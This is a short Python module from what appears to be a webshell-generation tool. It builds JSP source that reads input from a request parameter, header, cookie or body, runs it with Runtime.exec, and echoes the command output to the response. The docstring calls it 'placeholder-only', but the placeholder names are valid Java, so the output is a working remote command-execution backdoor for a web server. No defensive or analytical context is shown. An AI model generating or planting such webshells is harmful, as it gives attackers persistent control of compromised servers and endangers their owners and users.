"""JSP skeleton builder (placeholder-only, pure)."""

from __future__ import annotations

from ..spec import WebshellSpec

_IDENTIFIER_SAFE = set("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_")


def _param_name(spec: WebshellSpec) -> str:
    raw = (spec.param_name or "").strip()
    return raw if raw and set(raw) <= _IDENTIFIER_SAFE else "__PARAM__"


def build_jsp(spec: WebshellSpec) -> str:
    param = _param_name(spec)
    source = (spec.param_source or "GET").upper()
    if source == "HEADER":
        read = f'request.getHeader("{param}")'
    elif source == "COOKIE":
        read = f'request.getCookies() /* {param} */'
    elif source == "RAW_BODY":
        read = "new java.util.Scanner(request.getInputStream()).useDelimiter(\"\\\\A\").next()"
    else:
        read = f'request.getParameter("{param}")'
    return f"""<%
String __VAR__ = {read};
Process __PROC__ = Runtime.getRuntime().exec(__VAR__);
java.io.BufferedReader __READER__ = new java.io.BufferedReader(new java.io.InputStreamReader(__PROC__.getInputStream()));
String __LINE__;
while ((__LINE__ = __READER__.readLine()) != null) {{
    out.println(__LINE__);
}}
%>"""
